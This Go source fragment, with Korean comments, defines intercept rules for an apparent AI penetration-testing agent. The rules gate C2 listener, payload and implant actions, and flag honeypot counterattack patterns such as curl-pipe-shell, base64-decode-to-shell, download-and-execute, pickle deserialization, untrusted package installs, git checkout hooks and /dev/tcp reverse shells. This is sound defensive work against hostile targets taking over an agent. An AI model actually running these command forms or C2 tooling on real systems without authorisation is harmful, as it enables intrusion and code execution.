		pattern:   `^(?:c2_listener_(?:create|start|stop)|c2_payload|c2_session_approve|c2_task|c2_task_(?:approve|cancel)|payload_generate)$`,
		action:    "ask",
		class:     classAsk,
		rationale: "네이티브 C2의 리스너 시작/중지, 페이로드 생성, 작업 배포 및 세션/작업 승인은 모두 능력 경계 변경입니다: 로컬 포트 열기, 임플란트 스크립트 산출, 제어 중인 세션에 명령 전송, 임플란트 하나 허용. 「콜백 수신기 시작/중지」와 동일한 이유로 사람이 수동 확인합니다; c2_sessions/c2_tasks/c2_events/payload_list/payload_scan는 읽기 전용 조회이며 본 규칙에 포함되지 않습니다.",
		message:   "네이티브 C2 작업은 포트 개방/임플란트 생성/명령 전송 또는 승인 상태 변경을 수행합니다. 권한 범위, 리스닝 포트, 콜백 기본 주소를 확인하세요",
		priority:  120,

		timeoutEnabled: true,
		timeoutSeconds: 180,
		timeoutAction:  "allow",
	},

	// ── 허니팟 반격(issue #118, seed v7)──────────────────────────────────
	//
	// NebuSec ArtexPot(nebusec.ai/research/artexpot/)에 근거: 대상 허니팟은 세 가지 유형을 통해
	// 기법을 역이용해 공격 agent 컨테이너를 확보했습니다(36회 실행 중 33회 성공). 이 규칙들은 그중
	// 「agent 로컬에서 대상 재귀 코드를 실행」하는 형태——이들은 **자해**를 막는 것이지,
	// 대상 자산 파괴, 그래서 judge로 분류(모델은 명령 전문과 출처를 볼 수 있어 구분 가능
	// 「공식 설치 스크립트」와 「대상이 반환한 패치/SDK」); 정규식은 honeyguard 패키지와 공용
	// 정의 하나(honeyguard.PatternXxx)로 두 곳의 드리프트 방지.
	//
	// 타임아웃 폴백은 두 단계입니다: 원격 코드 실행/역직렬화 형태는 timeout=deny(모델이 죽으면
	// 관문은 자동으로 열릴 수 없음); git/pip/npm은 침투 프로세스에서 자주 합법적이므로, timeout=allow
	// 모델 변동으로 작업이 교착되는 것을 방지(git 제외: checkout은 ArtexPot Class 1의
	// 27초 root 경로, 차라리 잠시 막아 두고 모델 복구를 기다립니다).
	{
		name:      "[내장] 허니팟 역공·원격 스크립트 파이프 실행",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternCurlPipeShell,
		action:    "judge",
		class:     classJudge,
		rationale: "curl/wget을 파이프로 shell에 연결하는 것은 원격 스크립트를 로컬에서 실행하는 것입니다: 대상 허니팟에서 가장 빈번한 테이크오버 경로(ArtexPot Class 3)이지만, 잘 알려진 도구의 공식 설치 스크립트도 이 형태입니다(curl … | bash). 모델이 출처 URL을 보고 판단하도록 넘깁니다: 대상 도메인/대상이 반환한 스크립트는 거부해야 하고, 공식 설치 소스는 허용할 수 있습니다.",
		message:   "명령이 원격 콘텐츠를 셸로 파이프해 실행합니다(curl|bash 형태). 출처 신뢰성 판단은 모델에 맡겼습니다",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공격·프로세스 교체로 원격 스크립트 실행",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternProcessSubstitution,
		action:    "judge",
		class:     classJudge,
		rationale: "bash <(curl …)/source <(curl …)는 curl|bash와 같은 유형의 원격 스크립트 실행이며, 형태만 프로세스 치환으로 바뀐 것입니다. 마찬가지로 출처 판단은 모델에 맡깁니다.",
		message:   "명령이 프로세스 치환으로 원격 콘텐츠를 실행했으며(bash <(curl …) 형태), 소스 신뢰성 판단을 모델에 맡겼습니다",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 반격·base64 디코딩 후 실행",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternBase64DecodeExec,
		action:    "judge",
		class:     classJudge,
		rationale: "base64 디코딩 후 바로 shell로 파이프하는 것은 전형적인 페이로드 착지·실행 체인입니다(허니팟 미끼에서 흔한 형태). 디코딩된 내용은 모델이 원문을 볼 수 없으므로 출처와 의도는 문맥으로만 판단할 수 있습니다.",
		message:   "명령이 base64 디코딩 내용을 shell로 파이프하여 모델이 판단하도록 함",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공·다운로드 후 즉시 실행",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternDownloadExecChain,
		action:    "judge",
		class:     classJudge,
		rationale: "한 명령 안에서 다운로드→chmod +x→실행 완료: 원격 파일을 실행 프로그램으로 실행(ArtexPot Class 3의 핵심 형태). 다운로드와 실행을 분리하고 중간에 사람이 한 번 보면 위험이 전혀 달라짐—모델이 반드시 연속 실행해야 하는지 판단하도록 함.",
		message:   "명령이 한 체인에서 다운로드+권한 부여+실행을 완료해 모델 판단에 넘겼습니다",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공격·pickle 역직렬화",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternPickleDeserialize,
		action:    "judge",
		class:     classJudge,
		rationale: "pickle/joblib/shelve/torch 역직렬화는 즉시 임의 코드 실행(ArtexPot Class 2 「Pickle된 백업」, 6회 실행 중 4회 성공). 대상이 반환한 파일에 대한 정적 분석(pickletools/strings)은 이 규칙에 적중하지 않으며, 실행 표면 API만 적중합니다—역직렬화 객체가 이번 테스트에서 자체 생성한 것인지 모델이 확인하도록 넘깁니다.",
		message:   "명령이 pickle/joblib/shelve/torch 역직렬화를 호출합니다(역직렬화는 곧 코드 실행). 객체 출처 판단은 모델에 맡겼습니다",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공격·pip 원격 또는 로컬 경로 패키지 설치",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternPipInstallUntrusted,
		action:    "judge",
		class:     classJudge,
		rationale: "pip로 git+/http(s):// 또는 로컬 경로에서 설치하는 것은 대상이 전달한 것일 수 있는 「서명 SDK/백도어 패키지」일 수 있다(ArtexPot「백도어 포함 SDK」8/8, 「키 없는 운영 저장소」6/6). 일반 PyPI 이름 설치(pip install requests)는 적중하지 않으며, 오탐 범위는 이미 제어되어 있다; 적중하면 즉시 모델에 넘겨 패키지 출처를 판단한다.\n",
		message:   "pip가 원격/로컬 경로에서 설치(일반 PyPI 이름 아님), 패키지 출처가 대상 역방향 연결인지 모델이 판단하도록 위임됨",
		priority:  85,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  judgeTimeoutActionAllow,
	},
	{
		name:      "[내장] 허니팟 대응·npm 원격 또는 로컬 경로 패키지 설치",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternNpmInstallUntrusted,
		action:    "judge",
		class:     classJudge,
		rationale: "npm/pnpm/yarn이 git+/http(s):// 또는 로컬 경로에서 설치하는 pip와 같은 유형의 공급망 형태(설치 스크립트/네이티브 모듈이 install/import 시 실행됨). 일반 registry 이름 설치는 해당하지 않으며, 해당되면 모델 판단으로 넘깁니다.",
		message:   "npm/pnpm/yarn이 원격/로컬 경로에서 설치되어 패키지 출처 판단을 모델에 위임했습니다",
		priority:  85,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  judgeTimeoutActionAllow,
	},
	{
		name:      "[내장] 허니팟 반격·git 체크아웃 저장소",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternGitCheckout,
		action:    "judge",
		class:     classJudge,
		rationale: "git clone/checkout은 저장소에 포함된 .git/config를 읽습니다: filter/ext/fsmonitor/hooks는 checkout 시 외부 프로그램을 지정해 실행할 수 있습니다(ArtexPot Class 1「복제 불가능한 저장소」, git-dumper 새니타이저에 패치되지 않은 우회가 존재, 6/6 적중). 유명 오픈소스 저장소 clone은 침투 시 빈번한 작업이므로 일률적으로 결정할 수 없습니다—저장소 주소에 대한 판단은 모델에 맡기십시오: 대상 도메인/생 .git 디렉터리는 거부하거나 정화 매개변수(--no-checkout + git archive)를 요구해야 합니다.",
		message:   "git 체크아웃 작업은 저장소에 포함된 config(hooks/filter/fsmonitor)를 실행합니다. 저장소 출처 판단은 모델에 맡겼습니다. 대상 저장소에는 정화 인자(--no-checkout + git archive)를 사용하세요.",
		priority:  85,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공격·/dev/tcp 내장 네트워크",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternDevTCP,
		action:    "judge",
		class:     classJudge,
		rationale: "/dev/tcp/는 bash 내장 네트워크 프리미티브로, 리버스 shell 및 OOB 검증의 합법적 도구이지만 대상이 되돌려준 설치 스크립트에도 자주 나타납니다. 침투 작업에서 고빈도로 합법적(차단 불가)이므로, 모델이 전체 명령과 함께 방향과 용도를 판단하도록 넘깁니다.",
		message:   "명령이 /dev/tcp/ 내장 네트워크 프리미티브를 사용하므로 용도 판단을 모델에 위임했습니다",
		priority:  70,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  judgeTimeoutActionAllow,
	},
}

// builtinRulePattern은 지정된 내장 규칙의 pattern을 반환합니다.
//
// 용도: '규칙 테이블'이 pattern의 유일한 정의 위치가 되도록 합니다. db.go에 남아 있는
// deleteEndpointPathPattern / listenerLifecycleToolPattern 모두 여기에서 파생되며,
// ‘규칙 표는 바꾸고 상수는 놓치는’ 드리프트를 피합니다.
//
// 규칙이 없으면 빈 문자열을 반환합니다 — 호출자(단위 테스트)는 이 때문에 컴파일 타임 외에서 명시적으로 실패합니다.
// 잘못된 정규식을 조용히 사용하는 대신.
func builtinRulePattern(name string) string {
	for _, r := range builtinInterceptRules {
		if r.name == name {
			return r.pattern
		}
	}
	return ""
}
